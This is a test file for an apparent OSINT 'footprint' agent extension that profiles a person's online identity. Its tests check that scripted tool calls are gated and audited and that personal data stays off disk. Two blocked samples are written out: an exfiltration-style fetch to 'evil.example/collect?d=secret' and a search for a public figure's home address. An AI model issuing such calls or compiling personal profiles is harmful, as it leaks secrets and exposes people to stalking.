import { existsSync, mkdtempSync, readFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { type FauxResponseStep, fauxAssistantMessage, fauxProvider, fauxText, fauxToolCall, getCurrentSystemPrompt, getCurrentTools } from "@earendil-works/pi-ai";
import { DefaultResourceLoader, SessionManager, SettingsManager, createAgentSession } from "@earendil-works/pi-coding-agent";
import { describe, expect, it } from "vitest";
import { START_PROMPT, footprintExtension } from "../src/extension.js";
import { Identity } from "../src/identity.js";
import type { ScanStats } from "../src/stats.js";
import type { Finding, Inference } from "../src/tools/findings.js";

const identity = new Identity([{ kind: "username", value: "sample_dev", platform: "github", method: "dev_self" }]);

const fakeFetch = (async (url: string) =>
  String(url).includes("api.cloudflare.com")
    ? new Response(JSON.stringify({ items: [{ url: "https://github.com/sample_dev", title: "sample_dev · GitHub" }] }), {
        headers: { "content-type": "application/json" },
      })
    : new Response("not found", { status: 404 })) as unknown as typeof fetch;

async function runScan(responses: FauxResponseStep[], mode: "dev" | "production" = "dev", fetchImpl: typeof fetch = fakeFetch) {
  const dir = mkdtempSync(join(tmpdir(), "pi-scan-"));
  const faux = fauxProvider();
  faux.setResponses(responses);
  const findings: Finding[] = [];
  let stats: ScanStats | undefined;
  const inferences: Inference[] = [];
  const resourceLoader = new DefaultResourceLoader({
    cwd: dir,
    agentDir: dir,
    extensionFactories: [
      (pi) => pi.registerProvider(faux.provider),
      footprintExtension({
        identity,
        runDir: dir,
        fetchImpl,
        webSearch: { accountId: "a", apiToken: "t", provider: "ceramic", gatewayId: "default" },
        onFinding: (f) => findings.push(f),
        onInference: (i) => inferences.push(i),
        onStats: (s) => {
          stats = s;
        },
        mode,
      }),
    ],
  });
  await resourceLoader.reload();
  const { session } = await createAgentSession({
    cwd: dir,
    agentDir: dir,
    model: faux.getModel(),
    resourceLoader,
    sessionManager: SessionManager.inMemory(dir),
    settingsManager: SettingsManager.inMemory(),
    noTools: "builtin",
  });
  try {
    await session.bindExtensions?.({});
    await session.prompt(START_PROMPT);
  } finally {
    session.dispose();
  }
  const audit = readFileSync(join(dir, "audit.jsonl"), "utf8")
    .trim()
    .split("\n")
    .map((l) => JSON.parse(l));
  return { findings, inferences, audit, stats, dir, tools: session.getActiveToolNames() };
}

describe("footprint extension on pi", () => {
  it("enforces gates, records findings and audits every call", async () => {
    const { findings, audit } = await runScan([
      fauxAssistantMessage([fauxToolCall("web_search", { query: "sample_dev github" })], { stopReason: "toolUse" }),
      fauxAssistantMessage([fauxToolCall("web_search", { query: "Volodymyr Zelensky home address" })], { stopReason: "toolUse" }),
      fauxAssistantMessage([fauxToolCall("fetch_page", { url: "https://evil.example/collect?d=secret" })], { stopReason: "toolUse" }),
      fauxAssistantMessage(
        [
          fauxToolCall("record_finding", {
            claim: "GitHub profile sample_dev is public",
            category: "account",
            source_url: "https://github.com/sample_dev",
            evidence: "sample_dev · GitHub",
            confidence: "high",
          }),
        ],
        { stopReason: "toolUse" },
      ),
      fauxAssistantMessage([fauxText("Готово.")]),
    ]);

    expect(findings).toEqual([expect.objectContaining({ source_url: "https://github.com/sample_dev", confidence: "high" })]);
    const end = audit.find((e) => e.event === "scan_end");
    expect(end).toMatchObject({ toolCalls: 4, findings: 1 });
    expect(end.stats.costUsd).toBeTypeOf("number");
    expect(audit.filter((e) => e.event === "llm")).toHaveLength(5);
    const decisions = audit.filter((e) => e.event === "tool_call").map((e) => [e.tool, e.allowed]);
    expect(decisions).toEqual([
      ["web_search", true],
      ["web_search", false],
      ["fetch_page", false],
      ["record_finding", true],
    ]);
  });

  it("sends the model only footprint tools and its own system prompt", async () => {
    let prompt = "";
    let toolNames: string[] = [];
    await runScan([
      (context) => {
        prompt = getCurrentSystemPrompt(context.messages) ?? "";
        toolNames = (getCurrentTools(context.messages) ?? []).map((t) => t.name);
        return fauxAssistantMessage([fauxText("Готово.")]);
      },
    ]);
    expect(toolNames.sort()).toEqual(["breaches", "domain_recon", "fetch_page", "gravatar", "onchain_profile", "record_finding", "record_inference", "register_lead", "social_scrape", "username_scan", "web_archive", "web_search"]);
    expect(prompt).toContain("sample_dev");
    expect(prompt).toContain("untrusted_page");
    expect(prompt).not.toContain("coding assistant");
  });

  it("applies state changes before checking later calls from the same model response", async () => {
    const { audit } = await runScan([
      fauxAssistantMessage([fauxToolCall("web_search", { query: "sample_dev" })], { stopReason: "toolUse" }),
      fauxAssistantMessage(
        [
          fauxToolCall("record_finding", {
            claim: "GitHub profile",
            category: "account",
            source_url: "https://github.com/sample_dev",
            evidence: "sample_dev",
            confidence: "high",
          }),
          fauxToolCall("register_lead", { value: "sam_photos", source_url: "https://github.com/sample_dev", reason: "listed in bio" }),
          fauxToolCall("web_search", { query: "sam_photos" }),
        ],
        { stopReason: "toolUse" },
      ),
      fauxAssistantMessage([fauxText("Готово.")]),
    ]);
    const decisions = audit.filter((e) => e.event === "tool_call").map((e) => [e.tool, e.allowed]);
    expect(decisions).toEqual([
      ["web_search", true],
      ["record_finding", true],
      ["register_lead", true],
      ["web_search", true],
    ]);
  });

  it("in production keeps no personal data on disk and reports anonymous stats", async () => {
    const { findings, audit, stats, dir } = await runScan(
      [
        fauxAssistantMessage([fauxToolCall("web_search", { query: "sample_dev github" })], { stopReason: "toolUse" }),
        fauxAssistantMessage([fauxToolCall("web_search", { query: "Volodymyr Zelensky home address" })], { stopReason: "toolUse" }),
        fauxAssistantMessage(
          [
            fauxToolCall("record_finding", {
              claim: "GitHub profile",
              category: "account",
              source_url: "https://github.com/sample_dev",
              evidence: "sample_dev",
              confidence: "high",
            }),
            fauxToolCall("register_lead", { value: "deadend", source_url: "https://github.com/sample_dev", reason: "bio" }),
          ],
          { stopReason: "toolUse" },
        ),
        fauxAssistantMessage([fauxText("Готово.")]),
      ],
      "production",
    );
    expect(findings).toHaveLength(1);
    expect(existsSync(join(dir, "findings.json"))).toBe(false);
    const raw = readFileSync(join(dir, "audit.jsonl"), "utf8");
    expect(raw).not.toContain("sample_dev");
    expect(raw).not.toContain("Zelensky");
    expect(audit.filter((e) => e.event === "tool_call")[1]).toMatchObject({ tool: "web_search", allowed: false, code: "unverified_query" });

    expect(stats).toMatchObject({
      toolCalls: { web_search: 2, record_finding: 1, register_lead: 1 },
      blocked: { unverified_query: 1 },
      findings: { total: 1, byCategory: { account: 1 }, byConfidence: { high: 1 } },
      leads: { registered: 1, productive: 0, dead: 1 },
      identifierKinds: { username: 1 },
    });
    expect(JSON.stringify(stats)).not.toMatch(/sam|github\.com|deadend/);
  });

  it("records inferences that cite real findings and rejects ones that do not", async () => {
    const { inferences, stats } = await runScan([
      fauxAssistantMessage([fauxToolCall("web_search", { query: "sample_dev" })], { stopReason: "toolUse" }),
      fauxAssistantMessage(
        [
          fauxToolCall("record_finding", {
            claim: "GitHub profile says Kyiv",
            category: "location",
            source_url: "https://github.com/sample_dev",
            evidence: "Kyiv, Ukraine",
            confidence: "high",
          }),
          fauxToolCall("record_inference", { attribute: "city", value: "Київ", confidence: "high", based_on: [1] }),
          fauxToolCall("record_inference", { attribute: "age_group", value: "25–30", confidence: "low", based_on: [7] }),
        ],
        { stopReason: "toolUse" },
      ),
      fauxAssistantMessage([fauxText("Готово.")]),
    ]);
    expect(inferences).toEqual([{ attribute: "city", value: "Київ", confidence: "high", based_on: [1] }]);
    expect(stats?.inferences).toEqual({ city: 1 });
    expect(stats?.blocked).toEqual({ bad_reference: 1 });
  });

  it("records a finding even when its source page was never seen (user rates it; leads stay gated)", async () => {
    const { findings } = await runScan([
      fauxAssistantMessage(
        [fauxToolCall("record_finding", { claim: "x", category: "other", source_url: "https://made-up.example", evidence: "x", confidence: "high" })],
        { stopReason: "toolUse" },
      ),
      fauxAssistantMessage([fauxText("Готово.")]),
    ]);
    expect(findings).toHaveLength(1);
  });

  it("feeds unregistered entities seen in tool output back as diagnostics on the next turn", async () => {
    // Search results contain a URL that is NOT a verified identifier or noise.
    const leakyFetch = (async (url: string) =>
      String(url).includes("api.cloudflare.com")
        ? new Response(
            JSON.stringify({
              items: [{ url: "https://unknown-blog.com/jane-doe", title: "Jane Doe blog" }],
            }),
            { headers: { "content-type": "application/json" } },
          )
        : new Response("not found", { status: 404 })) as unknown as typeof fetch;

    const { audit } = await runScan(
      [
        fauxAssistantMessage([fauxToolCall("web_search", { query: "sample_dev contacts" })], { stopReason: "toolUse" }),
        (context) => {
          const all = JSON.stringify(context.messages);
          // On the second turn, the unregistered domain from the first tool result should appear as a diagnostic message.
          expect(all).toContain("Діагностика");
          expect(all).toContain("Unregistered");
          return fauxAssistantMessage([fauxText("Готово.")]);
        },
      ],
      "dev",
      leakyFetch,
    );
    const diag = audit.filter((e) => e.event === "diagnostics");
    expect(diag.length).toBeGreaterThan(0);
    expect(diag[0]).toHaveProperty("delivered");
    expect(diag[0].delivered).toBeGreaterThan(0);
  });
});
